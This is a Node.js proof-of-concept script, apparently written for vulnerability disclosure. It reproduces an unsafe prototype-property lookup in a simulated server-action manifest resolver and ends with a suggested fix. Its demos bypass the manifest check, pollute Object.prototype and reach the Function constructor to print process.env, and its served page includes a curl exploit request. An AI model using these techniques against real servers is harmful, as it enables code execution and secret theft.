/**
 * Reproduction of the prototype pollution / unsafe property access vulnerability.
 * 
 * The manifest lookup uses bundlerConfig[id] without hasOwnProperty check,
 * allowing access to prototype properties like:
 * - __proto__
 * - constructor  
 * - toString
 * - valueOf
 * - hasOwnProperty
 * 
 * This can:
 * 1. Bypass "module not in manifest" checks
 * 2. Be combined with prototype pollution for more severe attacks
 * 3. Cause unexpected behavior by accessing inherited properties
 */

import http from 'node:http';

/**
 * Simulates a server manifest - a plain object mapping action IDs to metadata.
 */
const serverManifest = {
    'legitimate-action': {
        id: '/app/actions/safe.js',
        name: 'safeAction',
        chunks: []
    }
};

console.log('[DEBUG] Manifest prototype chain:');
console.log('  manifest["__proto__"]:', serverManifest["__proto__"]);
console.log('  manifest["constructor"]:', serverManifest["constructor"]);
console.log('  manifest["toString"]:', serverManifest["toString"]);
console.log('  manifest["hasOwnProperty"]:', serverManifest["hasOwnProperty"]);

/**
 * Simulates the vulnerable resolveServerReference.
 * The issue: bundlerConfig[id] accesses prototype properties!
 */
function resolveServerReference(bundlerConfig, id) {
    console.log(`\n[LOOKUP] Accessing manifest["${id}"]`);
    
    // VULNERABILITY: No hasOwnProperty check!
    // This allows accessing __proto__, constructor, toString, etc.
    let resolvedModuleData = bundlerConfig[id];
    
    console.log(`[LOOKUP] Result:`, resolvedModuleData);
    console.log(`[LOOKUP] Truthy?`, !!resolvedModuleData);
    
    let name = '';
    
    if (resolvedModuleData) {
        // If we got a truthy value (including prototype properties), we enter this branch
        name = resolvedModuleData.name;
        console.log(`[LOOKUP] Using name from result: "${name}"`);
    } else {
        const idx = id.lastIndexOf('#');
        if (idx !== -1) {
            name = id.slice(idx + 1);
            const moduleId = id.slice(0, idx);
            console.log(`[LOOKUP] Fallback: trying manifest["${moduleId}"]`);
            resolvedModuleData = bundlerConfig[moduleId];
        }
        
        if (!resolvedModuleData) {
            throw new Error(`Could not find module "${id}" in manifest`);
        }
    }
    
    return {
        id: resolvedModuleData.id,
        name: name,
        chunks: resolvedModuleData.chunks,
        raw: resolvedModuleData
    };
}

/**
 * Demonstrate prototype pollution amplification.
 * If Object.prototype is polluted, the manifest lookup becomes exploitable.
 */
function demonstratePrototypePollution() {
    console.log('\n' + '='.repeat(60));
    console.log('PROTOTYPE POLLUTION AMPLIFICATION DEMO');
    console.log('='.repeat(60));
    
    // Simulate prototype pollution (could come from another vulnerability)
    // In real attacks this might happen via:
    // - JSON.parse with __proto__ 
    // - Unsafe object merge/clone
    // - Query parameter parsing
    // - etc.
    
    console.log('\n[POLLUTION] Simulating Object.prototype pollution...');
    Object.prototype.id = '/app/node_modules/malicious/index.js';
    Object.prototype.name = 'pwned';
    Object.prototype.chunks = [];
    
    try {
        // Now ANY lookup on the manifest will succeed!
        const result = resolveServerReference(serverManifest, 'nonexistent-action');
        console.log('[POLLUTION] Result for nonexistent action:', result);
        console.log('[POLLUTION] Attack succeeded! Module ID:', result.id);
    } finally {
        // Clean up
        delete Object.prototype.id;
        delete Object.prototype.name;
        delete Object.prototype.chunks;
    }
}

/**
 * Demonstrate accessing built-in prototype properties.
 */
function demonstratePrototypeAccess() {
    console.log('\n' + '='.repeat(60));
    console.log('PROTOTYPE PROPERTY ACCESS DEMO');
    console.log('='.repeat(60));
    
    const testIds = [
        '__proto__',
        'constructor', 
        'toString',
        'valueOf',
        'hasOwnProperty',
        '__defineGetter__',
        '__defineSetter__',
    ];
    
    for (const id of testIds) {
        try {
            const result = resolveServerReference(serverManifest, id);
            console.log(`\n[ACCESS] "${id}" -> BYPASSED CHECK!`);
            console.log(`[ACCESS] Got:`, typeof result.raw, result.raw?.name || '(no name)');
        } catch (e) {
            console.log(`\n[ACCESS] "${id}" -> Blocked: ${e.message}`);
        }
    }
}

/**
 * Show how constructor access could be dangerous.
 */
function demonstrateConstructorAccess() {
    console.log('\n' + '='.repeat(60));
    console.log('CONSTRUCTOR ACCESS ANALYSIS');
    console.log('='.repeat(60));
    
    // manifest["constructor"] returns Object constructor
    const ctor = serverManifest["constructor"];
    console.log('\n[CTOR] manifest["constructor"] =', ctor);
    console.log('[CTOR] constructor.name =', ctor.name);  // "Object"
    console.log('[CTOR] constructor.prototype =', ctor.prototype);
    
    // This could be used in creative ways:
    // - constructor.constructor = Function (can create new functions!)
    const FunctionCtor = ctor.constructor;
    console.log('[CTOR] constructor.constructor =', FunctionCtor);  // Function
    console.log('[CTOR] This is the Function constructor - could eval code!');
    
    // Demonstrate: Function constructor can create arbitrary functions
    const evil = FunctionCtor('return process.env');
    console.log('[CTOR] Created function via constructor.constructor:');
    console.log('[CTOR] FunctionCtor("return process.env")() =', evil());
}

const server = http.createServer(async (req, res) => {
    if (req.method === 'GET' && req.url === '/') {
        res.writeHead(200, { 'Content-Type': 'text/html' });
        res.end(`
<!DOCTYPE html>
<html>
<head><title>Prototype Access Vulnerability</title></head>
<body>
    <h1>Manifest Lookup Prototype Access</h1>
    
    <h2>The Problem</h2>
    <pre>let resolvedModuleData = bundlerConfig[id];  // No hasOwnProperty check!</pre>
    
    <p>This allows accessing prototype properties:</p>
    <ul>
        <li><code>__proto__</code> - Object.prototype</li>
        <li><code>constructor</code> - Object constructor</li>
        <li><code>toString</code> - Function</li>
        <li><code>hasOwnProperty</code> - Function</li>
    </ul>
    
    <h2>Attack Vectors</h2>
    <ol>
        <li><strong>Bypass manifest check</strong>: Prototype properties are truthy, passing the existence check</li>
        <li><strong>Prototype pollution amplification</strong>: If Object.prototype is polluted elsewhere, 
            the manifest lookup becomes exploitable</li>
        <li><strong>Constructor chain access</strong>: <code>constructor.constructor</code> = Function, 
            which can create arbitrary functions</li>
    </ol>
    
    <h2>Exploit</h2>
    <pre>curl -X POST http://localhost:3336/ -F '$ACTION_ID___proto__#exploit='</pre>
</body>
</html>
        `);
    } else {
        res.writeHead(200, { 'Content-Type': 'text/plain' });
        res.end('See server console for demo output');
    }
});

const PORT = process.env.PORT || 3336;
server.listen(PORT, () => {
    console.log(`[*] Server on http://localhost:${PORT}`);
    console.log('\nRunning vulnerability demonstrations...\n');
    
    demonstratePrototypeAccess();
    demonstrateConstructorAccess();
    demonstratePrototypePollution();
    
    console.log('\n' + '='.repeat(60));
    console.log('SUMMARY');
    console.log('='.repeat(60));
    console.log(`
The manifest lookup bundlerConfig[id] is unsafe because:

1. It accesses prototype properties (__proto__, constructor, etc.)
2. These are truthy, bypassing "not in manifest" checks
3. Combined with prototype pollution, ANY action ID becomes valid
4. constructor.constructor gives access to Function constructor

Fix: Use Object.hasOwn(bundlerConfig, id) or a Map instead of plain object
    `);
});
